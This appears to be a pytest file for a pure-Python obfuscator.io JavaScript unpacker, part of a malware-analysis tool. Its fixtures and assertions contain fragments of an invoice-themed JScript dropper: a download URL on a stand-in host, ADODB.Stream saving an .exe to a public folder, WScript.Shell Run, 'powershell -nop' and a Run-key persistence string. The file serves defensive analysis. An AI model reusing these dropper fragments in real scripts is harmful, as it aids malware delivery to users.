"""Own obfuscator.io unpacker (pure Python, no Node): string-array decoders
(plain / base64 / RC4), rotator, wrappers, proxy objects, object keys,
control-flow flattening."""

from __future__ import annotations

import base64
import sys
from pathlib import Path

from docutracex.parsers import js_deobf, js_obfio

URL = "http://cdn-update.example.net/invoice/factura-2026-0187.exe"


def _ms():
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))
    import make_samples
    return make_samples


def _rc4(data: str, key: str) -> str:
    s, j = list(range(256)), 0
    for i in range(256):
        j = (j + s[i] + ord(key[i % len(key)])) % 256
        s[i], s[j] = s[j], s[i]
    i = j = 0
    out = []
    for ch in data:
        i = (i + 1) % 256
        j = (j + s[i]) % 256
        s[i], s[j] = s[j], s[i]
        out.append(chr(ord(ch) ^ s[(s[i] + s[j]) % 256]))
    return "".join(out)


def _enc(s: str) -> str:
    """obfuscator.io's base64: utf-8 bytes, standard base64 with swapped case."""
    return base64.b64encode(s.encode("utf-8")).decode().swapcase().rstrip("=")


def test_real_obfuscator_io_heaviest_settings() -> None:
    r = js_deobf.deobfuscate(_ms().obf_obfuscatorio_rc4_js().decode())
    code = r["code"]
    assert URL in code and 'ActiveXObject("ADODB.Stream")' in code
    assert 'SaveToFile("C:\\\\Users\\\\Public\\\\factura.exe",2)' in code
    assert "parseInt" not in code and "switch" not in code and "_0x39b5" not in code
    assert "obfuscator.io:string-array" in r["methods"]
    assert "obfuscator.io:control-flow" in r["methods"]


def test_classic_sample_also_unpacked() -> None:
    code = js_deobf.deobfuscate(_ms().obf_obfuscatorio_js().decode())["code"]
    assert 'new ActiveXObject("WScript.Shell")' in code and "powershell -nop" in code


def test_rc4_decoder_with_rotator_and_wrapper() -> None:
    strings = ["WScript.Shell", URL, "Run", "12abc", "7xyz", "3"]
    key = "k9Q!"
    enc = [_enc(_rc4(s, key)) for s in strings]
    # array stored rotated left by 2: the old-style rotator turns it back
    stored = enc[-2:] + enc[:-2]
    arr = ",".join(f"'{e}'" for e in stored)
    code = (
        f"var _0xa1b2=[{arr}];"
        "(function(_0xc3d4,_0xe5f6){var _0x1a2b=function(_0x3c4d){while(--_0x3c4d){_0xc3d4['push'](_0xc3d4['shift']());}};"
        "_0x1a2b(++_0xe5f6);}(_0xa1b2,0x2));"
        "var _0xd00d=function(_0x1111,_0x2222){_0x1111=_0x1111-0x10;var _0x3333=_0xa1b2[_0x1111];"
        "var _0x4444='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';"
        "/* RC4: s-box, charCodeAt(i % key.length), String.fromCharCode(str.charCodeAt(y) ^ s[..]) */"
        "var x=_0x2222['charCodeAt'](0)^_0x3333['charCodeAt'](0);return String['fromCharCode'](x);};"
        "function _0x5555(_0x6666,_0x7777,_0x8888){return _0xd00d(_0x7777- -0x8,_0x6666);}"
        "var _0x9999=new ActiveXObject(_0x5555('k9Q!',0x8));"
        f"_0x9999[_0xd00d(0x12,'{key}')](_0xd00d(0x11,'{key}'));"
    )
    out = js_deobf.deobfuscate(code)["code"]
    assert 'new ActiveXObject("WScript.Shell")' in out
    assert f'_0x9999["Run"]("{URL}")' in out
    assert "_0xd00d" not in out and "_0x5555" not in out


def test_proxy_objects_and_control_flow() -> None:
    code = (
        "function _0x1a2b3c(){var _0x9f8e7d={'abcde':'2|0|1','fghij':function(_0x1,_0x2){return _0x1+_0x2;},"
        "'klmno':function(_0x3,_0x4){return _0x3(_0x4);},'pqrst':'cmd /c echo 2026-0187'};"
        "var _0x111111=_0x9f8e7d['abcde']['split']('|'),_0x222222=0x0;while(!![]){switch(_0x111111[_0x222222++]){"
        "case'0':var _0xbbbb=_0x9f8e7d['fghij'](_0xaaaa,'.example');continue;"
        "case'1':_0x9f8e7d['klmno'](run,_0x9f8e7d['pqrst']+_0xbbbb);continue;"
        "case'2':var _0xaaaa='host';continue;}break;}}"
    )
    out = js_deobf.deobfuscate(code)["code"]
    assert "switch" not in out and "_0x9f8e7d" not in out
    assert out.index("var _0xaaaa=") < out.index("var _0xbbbb=") < out.index("run(")
    assert "_0xbbbb=_0xaaaa+'.example';" in out and 'run(("cmd /c echo 2026-0187"+_0xbbbb))' in out


def test_ordinary_code_untouched() -> None:
    code = "var a = {}; a['x'] = 0x10 + 2; if (![]) { b = void 0; }"
    r = js_deobf.deobfuscate(code)
    assert r["changed"] is False


def test_arith_and_numbers() -> None:
    assert js_obfio.arith("0x2344+0x3b*0x76+-0x626*0xa") == 0x2344 + 0x3b * 0x76 - 0x626 * 0xa
    assert js_obfio.arith("-parseInt") is None
    out, n = js_obfio.t_numbers("f(-0x1d3f+0x12e3*-0x1+-0x9e*-0x4e,'0x10');")
    assert out == "f(2,'0x10');" and n == 1


def _valid_js(code: str) -> bool:
    import shutil
    import subprocess
    node = shutil.which("node")
    return not node or subprocess.run([node, "--check", "-"], input=code.encode(), capture_output=True).returncode == 0


def test_oldest_and_newest_templates_come_back_whole() -> None:
    for sample in (_ms().obf_obfuscatorio_old_js(), _ms().obf_obfuscatorio_wrappers_js()):
        code = js_deobf.deobfuscate(sample.decode())["code"]
        assert 'new ActiveXObject("ADODB.Stream")' in code and "ExpandEnvironmentStrings(\"%TEMP%\")" in code
        assert '.open("GET",' in code and "https://factura-sync.example.net/pago.php" in code
        assert "Run\\\\VisorFacturas" in code and '"cmd.exe /c start \\"\\" \\""' in code
        assert _valid_js(code) and "fromCharCode" not in code and "shift" not in code and "switch" not in code
        assert _valid_js(code)


def test_padding_is_not_decoded_as_data() -> None:
    alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
    assert js_obfio._b64(base64.b64encode(b"Type").decode(), alphabet) == "Type"


def test_reaching_the_global_object_is_not_a_layer() -> None:
    code = "var g=Function('return this')();\nvar x=new ActiveXObject('WScript.Shell');x.Run('calc');"
    out = js_deobf.deobfuscate(code)["code"]
    assert "globalThis" in out and "x.Run('calc')" in out and "return" not in out


def test_rewrites_keep_words_apart() -> None:
    assert js_obfio.t_bracket_to_dot("Symbol['iterator']in o")[0] == "Symbol.iterator in o"
    assert js_obfio.t_bracket_to_dot("class A{async['run'](){return['a'];}}")[0] == "class A{async['run'](){return['a'];}}"
    assert js_obfio.t_booleans("function f(){return![];}")[0] == "function f(){return false;}"


def test_rotator_that_cannot_be_solved_leaves_the_calls() -> None:
    items = ",".join(f"'cadena{i}'" for i in range(8))
    code = (f"function _0x1234(){{var _0x4444=[{items}];_0x1234=function(){{return _0x4444;}};return _0x1234();}}"
            "function _0x5678(_0xeeee,_0xffff){_0xeeee=_0xeeee-0x0;var _0x3333=_0x1234();var _0x9999=_0x3333[_0xeeee];return _0x9999;}"
            "(function(_0xaaaa,_0xbbbb){var _0xcccc=_0xaaaa();while(!![]){try{var _0xdddd=parseInt(_0x5678(0x1))/0x1;"
            "if(_0xdddd===_0xbbbb)break;else _0xcccc['push'](_0xcccc['shift']());}catch(_0x7777){_0xcccc['push'](_0xcccc['shift']());}}}"
            "(_0x1234,0x65));run(_0x5678(0x2));")
    out = js_deobf.deobfuscate(code)["code"]
    assert "run(_0x5678(" in out          # no string is better than the wrong one


def test_objects_of_constants_are_inlined_only_when_just_read() -> None:
    assert js_obfio._const_objects("var _0xa={_0xb:0x3,_0xc:'k'};f(_0xa._0xb,_0xa._0xc);").endswith("f(0x3,'k');")
    for used in ("f(o.a);o.a=2;", "f(o.a,o);", "f(o.b);", "f(o.a++);", "o.a();"):
        assert js_obfio._const_objects("var o={a:1};" + used) == "var o={a:1};" + used


def test_what_follows_a_removed_part_is_still_a_statement() -> None:
    out = js_obfio.t_object_keys("var o={};o.a={},function(m){run(m);}(o,1);")[0]
    assert out == "var o={'a':{}};!function(m){run(m);}(o,1);" and _valid_js(out)


def test_regular_expressions_and_comments_are_text() -> None:
    code = "(function(){x.replace(/['\"(\\/]/g,''); /* ( ' */ return a/b; // it's (\n})()"
    assert js_obfio._match(code, 0) == len(code) - 3
    assert js_obfio._split_top("/[,(]/.test(a),b/2,c") == ["/[,(]/.test(a)", "b/2", "c"]


def test_a_quote_inside_a_regular_expression_does_not_shift_the_strings() -> None:
    code = "x=s.replace(/['(]/g,'');y='\\x41'+'b';// it's\nz='\\x43';"
    out = js_deobf.deobfuscate(code)["code"]
    assert out == """x=s.replace(/['(]/g,'');y="Ab";// it's\nz="C";"""


def test_big_scripts_take_seconds() -> None:
    """Thousands of wrappers and aliases (a big bundle at the highest settings): one scan, not one per name."""
    import time
    n = 6000
    strings = ",".join(f"'cadena{i}'" for i in range(n))
    code = (f"function _0x1111(){{var _0x2222=[{strings}];_0x1111=function(){{return _0x2222;}};return _0x1111();}}"
            "function _0x3333(_0xaaaa,_0xbbbb){_0xaaaa=_0xaaaa-0x10;var _0xcccc=_0x1111();return _0xcccc[_0xaaaa];}")
    for i in range(n):
        code += (f"function _0xf{i:05x}(){{var _0xa{i:05x}=_0x3333;function _0xb{i:05x}(_0x1,_0x2){{return _0xa{i:05x}(_0x2- -0x5,_0x1);}}"
                 f"var _0xc{i:05x}={{'abcde':function(_0x5,_0x6){{return _0x5+_0x6;}}}};return _0xc{i:05x}['abcde'](_0xb{i:05x}(0x0,{i + 11}),'!');}}")
    t = time.monotonic()
    out = js_deobf.deobfuscate(code)["code"]
    assert time.monotonic() - t < 30 and len(code) > 1_000_000
    assert 'return ("cadena5999!")' in out and "_0x3333" not in out and "abcde" not in out
